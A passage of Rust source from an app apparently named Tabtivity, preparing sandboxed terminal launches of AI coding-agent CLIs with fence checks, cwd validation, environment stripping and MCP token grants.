    /// mux's listing cache once the process exists ([`PreparedLaunch::commit`]).
    mcp_stamped: Option<(String, String)>,
    /// The reattach record's row this launch writes at commit.
    mcp_record: Option<McpRecord>,
    mcp_spawn_guard: Option<crate::services::root_mcp::SpawnTokenGuard>,
    resume_claim: Option<crate::services::codex_bind::ResumeClaim>,
    /// The fence scope the spawn runs in, `None` for an unfenced one.
    fenced_scope: Option<String>,
    /// What that fence shows, for turning Local models only on under a running
    /// tab (`agent_privacy::tabs_seeing`).
    fence_view: Option<crate::services::agent_privacy::FenceView>,
    host_agent_tab: Option<crate::services::agent_fence::HostAgentTab>,
    /// A local agent's sandbox, home and CLI, for the hover card
    /// (`services::agent_features`); its API keys are read off the final env.
    features: Option<LocalAgentFeatures>,
    /// The agent as the Local models only gate judged it, for the re-check once
    /// its process is registered ([`recheck_privacy`]); `None` for anything else.
    privacy_check: Option<crate::services::agent_privacy::SpawnCheck>,
    spawned_tab_id: String,
    generation: SpawnGeneration,
    /// Released when this launch is dropped uncommitted ([`TunnelClaim`]).
    tunnel_claim: TunnelClaim,
}

/// What [`prepare`] learns of a local agent spawn for `agent_features`.
struct LocalAgentFeatures {
    cli: String,
    cwd: String,
    home: std::path::PathBuf,
    sandbox: crate::services::agent_features::Sandbox,
}

/// A spawn's sequence number ([`agent_fence::begin_spawn`]), taken before any
/// grant. Dropped uncommitted — a failed `prepare` or spawn — it hands the
/// number back ([`agent_fence::abandon_spawn`]).
///
/// [`agent_fence::begin_spawn`]: crate::services::agent_fence::begin_spawn
/// [`agent_fence::abandon_spawn`]: crate::services::agent_fence::abandon_spawn
struct SpawnGeneration {
    tab_id: String,
    seq: u64,
    kept: bool,
}

impl SpawnGeneration {
    fn begin(tab_id: &str) -> Self {
        Self { tab_id: tab_id.to_string(), seq: crate::services::agent_fence::begin_spawn(tab_id), kept: false }
    }
}

impl Drop for SpawnGeneration {
    fn drop(&mut self) {
        // The id ended with this failed spawn (no earlier one still live): no
        // PTY exists for a kill to tear down, so the rest of a tab's teardown
        // runs here — its MCP tokens and review sandbox, the turn binding and
        // Codex tracking `prepare` made, and the in-container process of an
        // earlier spawn whose kill landed stale while this one was prepared.
        if !self.kept && crate::services::agent_fence::abandon_spawn(&self.tab_id, self.seq) {
            crate::services::root_mcp_review::on_tab_gone(&storage::state_dir(), &self.tab_id);
            crate::services::agent_turn::on_tab_gone(&self.tab_id);
            crate::services::codex_bind::untrack_now(&self.tab_id);
            crate::services::sandbox::kill_tab_process(&self.tab_id);
        }
    }
}

/// A spawn's claim on the runtime tunnel it opened with its PTY id as owner
/// (`local_runtime::tunnel::open_for_spawn`). Dropped uncommitted — a failed
/// `prepare` or a failed spawn after it — it releases the owner
/// (`port_forward::close_for_tab`, which tells the tunnel too), unless a
/// process of the same id still runs and owns it ([`agent_fence::has_live_spawn`]).
///
/// [`agent_fence::has_live_spawn`]: crate::services::agent_fence::has_live_spawn
struct TunnelClaim {
    owner: Option<String>,
    release: fn(&str),
}

impl TunnelClaim {
    /// A claim for `pty_id` when this spawn opened (or tried to open) its
    /// runtime's tunnel, else an empty one.
    fn of(opened: bool, pty_id: &str) -> Self {
        Self { owner: opened.then(|| pty_id.to_string()), release: release_tunnel_owner }
    }

    fn keep(&mut self) {
        self.owner = None;
    }
}

fn release_tunnel_owner(owner: &str) {
    if !crate::services::agent_fence::has_live_spawn(owner) {
        crate::services::port_forward::close_for_tab(owner);
    }
}

impl Drop for TunnelClaim {
    fn drop(&mut self) {
        if let Some(owner) = self.owner.take() {
            (self.release)(&owner);
        }
    }
}

/// A tab's PTY of spawn `seq` is gone for good: the fence-level teardown
/// ([`agent_fence::on_tab_gone`]), then — only when `seq` is still the tab's
/// newest spawn — its MCP tokens and review sandbox and its turn binding. A
/// stale teardown (a kill landing after a respawn of the same id began)
/// touches none of the respawn's state. Whether it was current.
///
/// [`agent_fence::on_tab_gone`]: crate::services::agent_fence::on_tab_gone
pub fn on_tab_gone(tab_id: &str, seq: u64) -> bool {
    crate::services::agent_features::forget(tab_id, seq);
    if !crate::services::agent_fence::on_tab_gone(tab_id, seq) {
        return false;
    }
    crate::services::root_mcp_review::on_tab_gone(&storage::state_dir(), tab_id);
    crate::services::agent_turn::on_tab_gone(tab_id);
    true
}

/// The fence scope a Pusher binding records (gap 18): the scope of a local
/// agent the fence wraps, nothing for any other decision. A push preflight
/// with no recorded scope is refused, never run on the host.
fn push_fence_scope(
    decision: &crate::services::agent_fence::FenceDecision,
    local_agent: bool,
    scope_id: &str,
) -> Option<String> {
    match decision {
        crate::services::agent_fence::FenceDecision::Fenced { .. } if local_agent => Some(scope_id.to_string()),
        _ => None,
    }
}

/// Mark `env` as an agent's that runs unfenced in a Tabtivity-owned home on a
/// platform with no fence (`agent_shim::UNFENCED_ENV`; Windows only): a CLI
/// the agent types in its own shell reaches the `.cmd` shim, which then steps
/// aside instead of looking for Tabtivity's state under the agent home's
/// `APPDATA`. Always Tabtivity's value, never one the tab brought.
fn mark_unfenced_agent(env: &mut std::collections::HashMap<String, String>) {
    env.extend(crate::services::agent_shim::unfenced_marker(cfg!(windows), &crate::services::agent_bin::bin_dir()));
}

/// Windows: give an unfenced agent the agent PATH (or the PATH the tab
/// brought) with its home's copy of the send command
/// (`agent_bin::HOME_HELPER_DIR`) right after the shared one, so a CLI whose
/// own sandbox cannot read the state dir (Codex's elevated sandbox) still
/// finds `tabtivity-send`. A home without the copy (the assistant's) is left
/// on the PATH `build_command` gives it.
fn add_home_helpers_to_path(env: &mut std::collections::HashMap<String, String>, home: &std::path::Path) {
    let helpers = home.join(crate::services::agent_bin::HOME_HELPER_DIR);
    if !cfg!(windows) || !helpers.is_dir() {
        return;
    }
    let base = env.get("PATH").map(std::ffi::OsString::from).or_else(crate::paths::agent_launch_path);
    if let Some(base) = base {
        let path = crate::services::agent_bin::path_with_home_helpers(&base, &crate::services::agent_bin::bin_dir(), &helpers);
        env.insert("PATH".into(), path.to_string_lossy().into_owned());
    }
}

/// Whether a Pusher binding records that its tab runs unfenced on a
/// fence-less platform the user accepted (Windows; 2442g): only a local agent
/// whose decision is the "platform" one. Not the Host session (it gets no
/// Pusher), not an ssh or docker wrap, whose agent sits behind a boundary of
/// its own a host hook run would cross.
fn push_unfenced_host(decision: &crate::services::agent_fence::FenceDecision, local_agent: bool) -> bool {
    matches!(decision, crate::services::agent_fence::FenceDecision::NotApplicable { reason: "platform" }) && local_agent
}

/// Whether a local agent whose fence decision no explicit arm of [`prepare`]
/// handled may still spawn (screen 2026-11-12 H1). Only a decision whose
/// boundary really applied passes: "container" when the docker wrap ran,
/// "remote host" when the ssh wrap ran, the Host session, and a non-agent
/// ("shell"). Anything else — "container" with no container, a reason added
/// later — fails closed rather than running the CLI on the host unfenced.
fn unfenced_local_agent_allowed(
    decision: &crate::services::agent_fence::FenceDecision,
    docker_wrapped: bool,
    ssh_wrapped: bool,
) -> bool {
    use crate::services::agent_fence::{FenceDecision, HOST_SESSION_REASON};
    match decision {
        FenceDecision::NotApplicable { reason: "shell" } => true,
        FenceDecision::NotApplicable { reason: HOST_SESSION_REASON } => true,
        FenceDecision::NotApplicable { reason: "container" } => docker_wrapped,
        FenceDecision::NotApplicable { reason: "remote host" } => ssh_wrapped,
        _ => false,
    }
}

impl PreparedLaunch {
    /// Whether the spawn was handed a root/push MCP token (the sessions fold
    /// lists live tokens; the window emits its event on that).
    pub fn mcp_token_handed_out(&self) -> bool {
        self.mcp_adopted || self.mcp_spawn_guard.as_ref().is_some_and(|g| g.holds_token())
    }

    /// The spawn's sequence number: the PTY entry and its output route carry
    /// it, so every teardown names the spawn it ends.
    pub fn spawn_seq(&self) -> u64 {
        self.generation.seq
    }

    /// What [`recheck_privacy`] judges once the process is registered: taken before
    /// [`Self::commit`], which consumes the launch, and checked after it.
    pub fn privacy_check(&self) -> Option<crate::services::agent_privacy::SpawnCheck> {
        self.privacy_check.clone()
    }

    /// The process exists: keep the MCP token and the Codex resume claim,
    /// register the spawn (with its fence scope), and track/untrack it as a
    /// host agent tab — unless a teardown or a newer spawn of the id got there
    /// first.
    pub fn commit(mut self) {
        if let Some(guard) = self.mcp_spawn_guard.as_mut() {
            guard.keep();
        }
        if let Some(claim) = self.resume_claim.take() {
            claim.keep();
        }
        self.generation.kept = true;
        self.tunnel_claim.keep();
        let current = crate::services::agent_fence::register_tab(
            &self.spawned_tab_id,
            self.fenced_scope.as_deref(),
            self.generation.seq,
        );
        if !current {
            return;
        }
        crate::services::root_mcp::set_tab_stale(&self.spawned_tab_id, self.mcp_stale);
        if let Some((session, mark)) = self.mcp_stamped.take() {
            crate::services::session_mux::mux().note_mcp_mark(&session, &mark);
        }
        if let Some(record) = self.mcp_record.take() {
            record.apply();
        }
        match self.features.take() {
            Some(f) => crate::services::agent_features::record(&self.spawned_tab_id, crate::services::agent_features::Spawn {
                seq: self.generation.seq,
                cli: f.cli,
                cwd: f.cwd,
                home: Some(f.home),
                sandbox: Some(f.sandbox),
                api_keys: crate::services::agent_features::api_keys_in(&self.opts.env),
            }),
            None => crate::services::agent_features::forget_tab(&self.spawned_tab_id),
        }
        if let Some(view) = self.fence_view.take() {
            crate::services::agent_fence::note_live_fence_view(&self.spawned_tab_id, self.generation.seq, view);
        }
        // The session a PTY-less spawn (a phone-started headless tab) lives in.
        if let Some(session) = self.opts.tmux_session.as_deref() {
            crate::services::agent_fence::note_live_tmux(&self.spawned_tab_id, self.generation.seq, session);
        }
        // A local model's tab: its conversations are not cleared while it runs.
        if let Some(home) = self.opts.env.get("VIBE_HOME") {
            crate::services::agent_fence::note_vibe_home(
                &self.spawned_tab_id,
                self.generation.seq,
                std::path::Path::new(home),
            );
        }
        match self.host_agent_tab.take() {
            Some(tab) => crate::services::agent_fence::track_host_agent_tab(&self.spawned_tab_id, tab),
            None => crate::services::agent_fence::untrack_host_agent_tab(&self.spawned_tab_id),
        }
    }
}

/// The config override that keeps a remote host's Codex TUI in-process.
const CODEX_NO_DAEMON_OVERRIDE: &str = "features.daemon_auto_start=false";

/// Keep a Codex TUI on a remote host in-process, as `--no-daemon` keeps a
/// local one. Otherwise the first tab's TUI starts a shared `app-server` that
/// holds every later tab's thread with the first tab's environment, and the
/// remote Chat (`services::remote_transcript::codex`) would show one tab's
/// conversation in another (Codex 0.171.0, `scripts/verify-cli/codex/rollout_fd.py`).
/// A `-c` override rather than the flag: the host's Codex version is not
/// known here, and a build too old for the flag exits on it, while an unknown
/// feature key is ignored (0.170.0 checked). 0.175.0 deprecated `-c` and exits
/// on an unknown key (`unknown configuration field …`), `daemon_auto_start`
/// still being known there: if a release drops it, this override must go.
fn keep_remote_codex_in_process(opts: &mut crate::terminal::PtyOptions) {
    if opts.cmd != "codex" || !crate::services::agent_versions::codex_runs_tui(&opts.args) {
        return;
    }
    if opts.args.iter().any(|a| a == "--no-daemon" || a.contains("daemon_auto_start")) {
        return;
    }
    // Appended, where `--no-daemon` goes for a local tab: after `resume <id>` too.
    opts.args.extend(["-c".to_string(), CODEX_NO_DAEMON_OVERRIDE.to_string()]);
}

/// Assemble a tab's launch from its `PtyOptions`. `pool` is the window's
/// remote pool, which a remote project's ssh wrap dials through; `None`
/// refuses such a spawn — the headless path only ever starts local tabs.
/// Async only for that dial.
pub async fn prepare(
    mut opts: PtyOptions,
    pool: Option<&crate::services::remote::RemotePoolState>,
) -> Result<PreparedLaunch, String> {
    // The AI switch: no agent starts while it is off — the window's tabs and
    // the sidecar's headless spawns alike. Read off the caller's options,
    // before any wrap renames the program. A tab whose agent still runs in
    // its local tmux session (a restart) only reattaches, so it is let through:
    // a running agent must stay reachable, if only to stop it. Its input is
    // gated like any agent's (`ai`).
    let ai = is_ai_spawn(&opts);
    // What the Windows session host takes: every agent, its CLI's sign-in
    // included (the switch above lets a sign-in through; the host must take
    // it too, or the phone that asked for it never finds its session).
    #[cfg(windows)]
    let agent_launch = is_agent_launch(&opts);
    let mut host_attach_only = false;
    if ai && crate::services::ai_switch::is_off() {
        let (project, host, session, local_only) =
            (opts.project_id.clone(), opts.remote_host_id.clone(), opts.tmux_session.clone(), opts.local_only);
        let rejoins = app_core::rt::spawn_blocking(move || {
            session.is_some_and(|s| reattaches_session(project.as_deref(), host.as_deref(), &s, local_only))
        })
        .await
        .unwrap_or(false);
        if !rejoins {
            return Err(crate::services::ai_switch::AI_OFF.to_string());
        }
        // Only the rejoin was let through: a session that ended meanwhile
        // must not be started again by a create-or-attach.
        host_attach_only = true;
    }
    // Resolve empty cwd to Tabtivity's root workspace directory (an assistant
    // chat's cwd is its own folder, set by the gate below).
    if opts.cwd.is_empty() && opts.assistant.is_none() {
        let root_dir = storage::root_work_dir();
        std::fs::create_dir_all(&root_dir).map_err(|e| {
            format!(
                "create root workspace '{}': {e}",
                root_dir.to_string_lossy()
            )
        })?;
        opts.cwd = root_dir.to_string_lossy().into_owned();
    }

    // A tab saved by an older build names the app's variables by the old
    // prefix; everything below reads the current names. Nothing to move while
    // the prefix is unchanged.
    crate::brand::PAIR.adopt_legacy_env(&mut opts.env);

    // Every control variable is Tabtivity's to set; one that arrived with
    // the tab came from its persisted layout (gap 17). Dropped before any
    // step below reads `env`.
    let planted = strip_control_env(&mut opts.env);
    if !planted.is_empty() {
        eprintln!("launch_prep: tab '{}' brought {}; dropped", opts.id, planted.join(", "));
    }

    // The chat assistant's scope (plan "Call sites", rows 1-3): the options of
    // a chat are rewritten to what the backend builds for it, whatever the
    // caller sent, and every other spawn is checked not to be one in disguise.
    let state_dir = storage::state_dir();
    let assistant_plan = assistant_gate(&mut opts, &state_dir, settings_assistant_enabled())?;
    let assistant = assistant_plan.is_some();

    // The renderer's two authority flags (`sandbox`, `local_only`) are re-derived
    // here from `projects.json` in the state dir — the one project record a
    // containerized agent cannot write, unlike the persisted tab layout the
    // renderer rehydrates them from (which lives inside the project tree). Without
    // this a planted layout entry declaring `location: "local"` skipped both the
    // docker wrap and the ssh wrap and ran its argv on the host. Runs first, so
    // every step below sees the enforced values.
    if !assistant {
        crate::services::sandbox::enforce_spawn_authority(&mut opts);
    }

    // Pinned-tier hard refusals (`docs/vm_projects_plan.md`,
    // `docs/done/remote_only_projects_plan.md`): a VM or remote-only project has no
    // tree on this machine, so the remote→local fallback that exists elsewhere
    // is refused outright — for a VM it is the untrusted agent stepping outside
    // the boundary — and a spawn while the VM is down refuses with a sentinel
    // rather than downgrading to a host shell. Checked against the state-dir
    // `projects.json` (the record an in-VM agent cannot write), like the
    // authority flags above, so a planted `location: "local"` in a layout
    // cannot pull a tab off the host. Before the mirror-cwd step below, which
    // creates the mirror folder.
    if let Some(pid) = opts.project_id.as_deref().filter(|_| !assistant) {
        let pin = Pin::of(crate::services::remote::remote_target_for(pid).map(|t| t.spec).as_ref());
        let running = pin == Pin::Vm && crate::services::vm::is_running(pid);
        if let Some(refusal) = pinned_spawn_refusal(pin, running, opts.local_only, &opts.id) {
            return Err(refusal);
        }
        if let Some(host_id) = opts.remote_host_id.as_deref().filter(|h| *h != crate::services::remote::PRIMARY_HOST) {
            let host = crate::services::remote::compute_hosts_for(pid).into_iter().find(|h| h.id == host_id);
            if let Some(refusal) = synced_worker_spawn_refusal(pin, host.as_ref(), &opts.id) {
                return Err(refusal);
            }
        }
    }

    // SSH-sync Phase 1: a LOCAL-running tab on a REMOTE project runs in the
    // project's local mirror — it can't reach the remote tree. Resolve the cwd to
    // the mirror here (authoritative, OS-correct path) and ensure it exists, so a
    // local agent/shell tab spawns in the synced twin rather than a stale cwd.
    if opts.local_only && !assistant {
        if let Some(pid) = opts.project_id.clone() {
            if crate::services::remote::remote_target_for(&pid).is_some() {
                let entry = crate::services::remote::project_entry(&pid)?;
                let mirror = local_tab_mirror(&entry, &state_dir).ok_or_else(|| {
                    crate::services::remote::remote_only_refusal(&format!(
                        "tab '{}' would run on this computer, but this project keeps no local copy.",
                        opts.id
                    ))
                })?;
                opts.cwd = mirror.to_string_lossy().into_owned();
            }
        }
    }

    // O#149: `cwd` is caller-supplied and, unlike `sandbox`/`local_only` above,
    // was never checked against the project it claims to belong to — a tab could
    // carry a trusted `project_id` (which decides sandbox/local_only, and rides
    // into the resume/remote-control logic below) next to a `cwd` naming an
    // unrelated path, and nothing stopped it from spawning there with that
    // project's authority. Exempt only a truly-remote, non-`local_only` tab:
    // its `cwd` names a path on the far host, which this process has no way to
    // check (the ssh-wrapped command below does the `cd` on that side).
    // (An assistant chat's cwd is the chat's own folder, built and created by
    // the gate; there is no project it could claim to belong to.)
    if let Some(pid) = opts.project_id.clone().filter(|_| !assistant) {
        // Box scope (`box:<id>`): the tab may live in the box folder, any member
        // project's root, or a remote member's local mirror — the co-accessible
        // set the box exists to create. An unknown box fails closed, same
        // posture as an unknown project below.
        if let Some(box_id) = crate::services::box_store::box_id_of_scope(&pid) {
            let roots = crate::services::box_store::box_allowed_roots(box_id)
                .ok_or_else(|| format!("terminal: unknown box scope '{pid}'"))?;
            if !roots.iter().any(|root| cwd_within(&opts.cwd, root)) {
                return Err(format!(
                    "terminal: refusing to spawn tab '{}' at '{}' — outside box scope '{pid}' (allowed: box folder + member roots)",
                    opts.id, opts.cwd
                ));
            }
        } else {
            let is_remote = crate::services::remote::remote_target_for(&pid).is_some();
            if !is_remote || opts.local_only {
                let allowed: std::path::PathBuf = if is_remote {
                    // local_only tab of a remote project: cwd was just resolved
                    // above to exactly this, so this only ever rejects a caller
                    // that skipped that resolution and supplied its own cwd.
                    crate::services::remote_sync::mirror_dir(&pid)
                } else {
                    crate::services::sandbox::project_dir_for(&pid)
                        .map(std::path::PathBuf::from)
                        .ok_or_else(|| {
                            format!("terminal: project '{pid}' has no known directory")
                        })?
                };
                if !cwd_within(&opts.cwd, &allowed) {
                    return Err(format!(
                        "terminal: refusing to spawn tab '{}' at '{}' — outside project '{pid}''s directory ({})",
                        opts.id,
                        opts.cwd,
                        allowed.display()
                    ));
                }
            }
        }
    }

    // Local-models-only projects (`services::agent_privacy`): an agent in one —
    // or one whose working directory is inside one — starts only as a verified
    // local-model launch, else it is refused here, before anything is built
    // for it. Runs after the authority and cwd checks above, so the project
    // and folder it judges are the backend's own; it asks the local Ollama,
    // hence off the async runtime. A chat assistant has no project folder.
    let mut privacy_check = None;
    if !assistant {
        let gated = opts.clone();
        opts = app_core::rt::try_blocking("Local models only", move || crate::services::agent_privacy::gate(gated)).await?;
        privacy_check = crate::services::agent_privacy::SpawnCheck::of(&opts);
    }

    // A local-model tab on a runtime other than Ollama (`PtyOptions::
    // local_runtime`, `docs/local_runtimes_plan.md` decision 8): the id is
    // looked up in `settings.json` now (an unknown one, a server, a CLI not
    // wired for runtimes refuses), and the runtime's config is written from
    // the saved record — the vibe home here, OpenCode's provider below in
    // place of the loaded-Ollama-models one. Reads settings and asks the
    // runtime, hence off the async runtime. Absent: nothing changes.
    // An agent tab on the model server of the machine it runs on
    // (`PtyOptions::host_runtime`, `local_runtime::host_spawn`): decided here,
    // before the tunnel, the lanes and every default, from the saved record
    // and the tab's machine; its line replaces what the renderer sent, and
    // the renderer's wiring variables are dropped. Its owner check and wiring
    // follow once the machine's connection is made (the ssh wrap below).
    // Reads settings and `projects.json`, hence off the async runtime.
    let host_plan = if opts.host_runtime.is_some() && !assistant {
        let spawning = opts.clone();
        let (spawned, plan) = app_core::rt::try_blocking("Model server on the machine", move || {
            let mut spawning = spawning;
            crate::services::local_runtime::host_spawn::prepare_spawn(&mut spawning).map(|plan| (spawning, plan))
        })
        .await?;
        opts = spawned;
        plan
    } else if opts.host_runtime.is_some() {
        return Err(format!("{}: a chat never runs on a model server", crate::services::local_runtime::launch::LAUNCH_REFUSED));
    } else {
        None
    };

    // A tab the user started on a runtime on a connected machine opens its
    // tunnel first, owned by the tab's PTY id (the PTY teardown's
    // `port_forward::close_for_tab` releases it). Only with `user_started` and
    // the window's pool: a restored tab, the phone's sidecar and every
    // backend-built spawn open nothing (plan decision 4).
    crate::services::local_runtime::tunnel::open_for_spawn(&opts.id, opts.local_runtime.as_deref(), opts.user_started, pool).await;
    // Every failure from here on (this function's, or the spawn's after it)
    // releases that owner again; the commit keeps it.
    let tunnel_claim = TunnelClaim::of(
        crate::services::local_runtime::tunnel::spawn_opens(opts.user_started, pool.is_some(), opts.local_runtime.as_deref()),
        &opts.id,
    );
    let runtime_spawn = if opts.local_runtime.is_some() {
        let spawning = opts.clone();
        let (spawned, plan) = app_core::rt::try_blocking("Local runtime", move || {
            let mut spawning = spawning;
            crate::services::local_runtime::launch::prepare_spawn(&mut spawning).map(|plan| (spawning, plan))
        })
        .await?;
        opts = spawned;
        plan
    } else {
        None
    };

    // The tab's scope, for the agent shims a shell tab may run
    // (`services::agent_shim`): its project or box, else the root console.
    let scope = crate::services::agent_home::scope_of(opts.project_id.as_deref());
    let project_dir = opts.project_id.as_deref().filter(|_| !assistant).map(|pid| {
        let box_folder = crate::services::box_store::box_id_of_scope(pid).and_then(|id|
            crate::services::box_store::read_boxes().ok()?.into_iter().find(|b| b.id == id)?.folder);
        let remote = crate::services::remote::remote_target_for(pid);
        let local = crate::services::sandbox::project_dir_for(pid).unwrap_or_default();
        let mirror = crate::services::remote_sync::mirror_dir(pid).to_string_lossy().into_owned();
        scope_root_for(&local, remote.as_ref().map(|r| r.spec.remote_path.as_str()), &mirror, box_folder.as_deref(), opts.local_only).to_string()
    });
    set_scope_env(&mut opts.env, scope, project_dir.as_deref());

    // Resolve agent-session resume args (Claude `--resume`, Codex `resume …`)
    // BEFORE any ssh wrapping. `wrap_pty_options` rewrites `opts.cmd` to "ssh",
    // after which the resolver (which dispatches on `cmd == "claude"|"codex"`)
    // would no longer recognise the tab — so a remote agent tab would never get
    // its resume args. Resolving here keeps remote Claude/Codex tabs resumable;
    // the resolved `--resume`/`resume` args ride along into the remote command
    // string built by `wrap_pty_options`. (For local tabs this is the same
    // resolution `spawn_pty` used to do; it no longer does, to avoid resolving
    // twice.)
    // (A chat's session is resolved once its argv is built, below.)
    // Some resolvers consume --continue (Copilot pins a --session-id instead).
    let requested_resume = crate::services::agent_defaults::resumed(&opts.cmd, &opts.args);
    if !assistant {
        let resolving = opts.clone();
        opts = match tokio::task::spawn_blocking(move || crate::services::agent_session::resolve_agent_session_bounded(resolving)).await {
            Ok(resolved) => resolved,
            Err(e) => return Err(format!("Agent session: {e}")),
        };
    }

    // Resolve the fourth authority axis while cmd/cwd still describe the agent
    // itself.  A local project member gets its own root plus the union of every
    // box it belongs to; a box-scoped tab gets that box's roots.  Remote agents
    // are reported as not applicable (local paths mean nothing on the far host).
    // Root resolution is backend-owned and unknown scopes fail closed.
    let remote_agent_run = !opts.local_only
        && opts
            .project_id
            .as_deref()
            .is_some_and(|id| crate::services::remote::remote_target_for(id).is_some());
    let local_model_run = !remote_agent_run && (opts.local_model || crate::services::agent_api_keys::is_local_model(&opts));
    if local_model_spawn_judged(crate::services::server::is_server(), local_model_run) {
        // Reads `/proc` (the listener's owner): off the async workers.
        tokio::task::spawn_blocking(local_model_listener_ok)
            .await
            .map_err(|e| format!("Local model: {e}"))??;
    }
    let mut resume_claim = if opts.cmd == "codex" && !remote_agent_run && !assistant {
        crate::services::codex_bind::reserve_resume(&mut opts)
    } else {
        None
    };
    let agent_spawn = crate::services::agent_fence::is_agent(&opts);
    // A local tab of a CLI that prints its model list on its own: its model
    // sheets' kept list is refreshed in the background (`model_catalog`).
    if agent_spawn && !remote_agent_run && !assistant && !opts.sandbox && !opts.local_model && opts.remote_host_id.is_none() {
        crate::services::model_catalog::refresh(crate::services::root_mcp::basename(&opts.cmd), opts.project_id.as_deref());
    }
    let fence_roots = if assistant {
        // A chat has no project, box or root folder: the fence binds only its
        // home and its work folder (a support mount, `agent_fence`).
        Some(Vec::new())
    } else if agent_spawn && !remote_agent_run {
        Some(
            crate::services::agent_fence::roots_for_scope(
                opts.project_id.as_deref(),
                opts.local_only,
            )
            .ok_or_else(|| {
                format!(
                    "Agent sandbox: unknown project or box scope '{}'; agent '{}' was not started.",
                    opts.project_id.as_deref().unwrap_or("root"),
                    opts.id
                )
            })?,
        )
    } else {
        None
    };

    // Agent-native working-root flags are portable metadata, not the OS
    // boundary: pass them on every platform for local multi-root runs.  Pick the
    // root containing cwd as "own" so box-scoped member tabs do not receive a
    // redundant flag for the directory they already started in.
    let mut added_box_roots = Vec::new();
    if let Some(roots) = fence_roots.as_deref() {
        let own = roots
            .iter()
            .filter(|root| std::path::Path::new(&opts.cwd).starts_with(root))
            .max_by_key(|root| root.components().count())
            .cloned()
            .unwrap_or_else(|| std::path::PathBuf::from(&opts.cwd));
        added_box_roots = crate::services::agent_fence::add_box_root_args(&mut opts, roots, &own);
    }

    // The spawn's generation, before any grant: a teardown of an earlier spawn
    // of this id that lands from here on leaves what this spawn is handed
    // alone (gap 18).
    let generation = SpawnGeneration::begin(&opts.id);

    // The root console's extra rights (`services::root_mcp`): a LOCAL agent in
    // the ROOT scope — and no other spawn — is handed the MCP endpoint and its
    // per-run token. Decided here from the same `project_id` that picks the
    // fence roots above, while `cmd`/`args` still describe the agent itself, so
    // the config rides into the bubblewrap argv unchanged.
    //
    // The contained reader (`services::mail_reader`): an agent spawn into a VM
    // project whose TRUSTED record carries `mail_reader` gets a per-tab token of
    // class `Reader` and the guest-side URL, riding the remote command's
    // environment. Every other local project agent gets the schedule and push
    // lanes (and, in the window, the markup questions lane), every local agent
    // the read-only help lane. All of it is decided in `grant_lanes` against
    // this process's listener (`runtime()`: the window's, or the Mobile
    // host's, which serves no root, reader or markup lane).
    // Whether an OpenCode inline config was here before the lanes merged
    // their MCP servers into one (below, the local-models config yields only
    // to that earlier one).
    let opencode_inline_before_lanes = opts.env.contains_key(crate::services::agent_api_keys::OPENCODE_INLINE_ENV);
    //
    // A launch that only *reattaches* a local agent session gets no grant: the
    // session ignores the new environment, so its agent keeps the tokens it
    // started with, and a fresh set would be minted for nobody. The session's
    // MCP stamp says whether those still work (`root_mcp_mark`), read once for
    // every tab of a restore.
    // An AI-off rejoin (`host_attach_only` so far) was let through on the
    // mux's live `has`: its plan reads the same, never only the cache.
    let local_session = local_session_plan(&opts, agent_spawn, remote_agent_run, host_attach_only).await;
    let verdict = local_session.as_ref().map_or(Reattach::Create, |plan| plan.verdict);
    // A stale session whose lanes the reattach record can revive
    // (`root_mcp_reattach`, every guard passed) is granted as a create, against
    // the current settings and trusted entries; once the fence is decided
    // below, each fresh session either takes the recorded token's place or is
    // revoked, and nothing fresh reaches the session.
    let revive_row = local_session.as_ref().and_then(|plan| plan.revive.clone());
    let reviving = revive_row.is_some();
    // A revival only rejoins the session it judged alive. One that ended
    // since (the listing is cached for 3 s, the spawn comes later) must not
    // be created again by a create-or-attach: a fresh agent with no token,
    // re-stamped with the revived grant, while the revived tokens stay live
    // with no holder.
    host_attach_only |= reviving;
    // The agent's own program, before any wrap renames it: what a revival
    // later asks about its reconnecting (`root_mcp_reattach::cli_revives`).
    let agent_stem = crate::services::root_mcp::basename(&opts.cmd).to_string();
    let agent_local_model = crate::services::root_mcp::is_local_model(&opts);
    let mut mcp_adopted = false;
    let mut mcp_stamped = None;
    // A host-model tab gets no lane at all (`host_spawn`, decision 8).
    let root_agent = if host_plan.is_some() {
        false
    } else if verdict == Reattach::Create || reviving {
        let root_agent = crate::services::root_mcp::grant_lanes(
            &mut opts,
            agent_spawn,
            crate::services::root_mcp::runtime(),
            crate::services::root_mcp::tokens(),
            &storage::state_dir(),
        );
        // A session created now is stamped with the grant it was given.
        if let (Some(plan), Some(runtime), false) = (local_session.as_ref(), crate::services::root_mcp::runtime(), reviving) {
            if plan.stamps {
                let grant = crate::services::root_mcp::root_mcp_reattach::stamp_grant(&opts.env);
                let mark = crate::services::root_mcp::root_mcp_mark::Mark {
                    nonce: runtime.generation.clone(),
                    grant,
                    port: runtime.port,
                }
                .render();
                mcp_stamped = opts.tmux_session.clone().map(|session| (session, mark.clone()));
                opts.mcp_mark = Some(mark);
            }
        }
        root_agent
    } else {
        if verdict == Reattach::Live {
            if let Some(grant) = local_session.as_ref().and_then(|plan| plan.own_grant.as_deref()) {
                mcp_adopted = crate::services::root_mcp::tokens().adopt(grant, &opts.id);
            }
        }
        crate::services::root_mcp::is_root_agent(&opts, agent_spawn)
    };
    let mut mcp_stale = verdict == Reattach::Stale && !reviving;
    let mut mcp_spawn_guard = agent_spawn
        .then(|| crate::services::root_mcp::SpawnTokenGuard::new(&opts));
    // The push token, if `grant_lanes` minted one; its binding learns the fence
    // scope once the fence is decided below.
    let push_token = opts.env.get(crate::services::root_mcp::GIT_TOKEN_ENV).cloned();

    // Model defaults cannot affect MCP authority. In particular Vibe's native
    // VIBE_ACTIVE_MODEL is also an older local-model tab's marker, so inject
    // it only after grant_lanes has decided every lane from the original tab.
    // Nor a host-model tab: its model is the one it was started on.
    if !assistant && !requested_resume && host_plan.is_none() {
        crate::services::agent_defaults::apply(&mut opts);
    }

    // A local OpenCode is offered exactly the models Ollama has loaded (see
    // `services::local_drivers::opencode_loaded_models_config`) — handed over as an
    // inline config, never written into OpenCode's own. A remote run's OpenCode
    // talks to the far host's Ollama, and an inline config the user set wins.
    // The MCP servers the lanes merged into a config of their own carry over.
    const OPENCODE_INLINE: &str = crate::services::agent_api_keys::OPENCODE_INLINE_ENV;
    // (A chat's profile builds its own config, tools off, and the user's
    // environment's never wins: `assistant::launch_line` sets it.)
    // A runtime tab's OpenCode gets the runtime's provider instead, whatever
    // the app's environment holds (the tab cannot work without it), and
    // Ollama is never asked for its loaded models.
    if let Some(cfg) = runtime_spawn.as_ref().and_then(|spawn| spawn.opencode_config.clone()) {
        let cfg = match opts.env.get(OPENCODE_INLINE) {
            Some(lanes) => crate::services::root_mcp::merge_opencode_mcp(&cfg, lanes),
            None => cfg,
        };
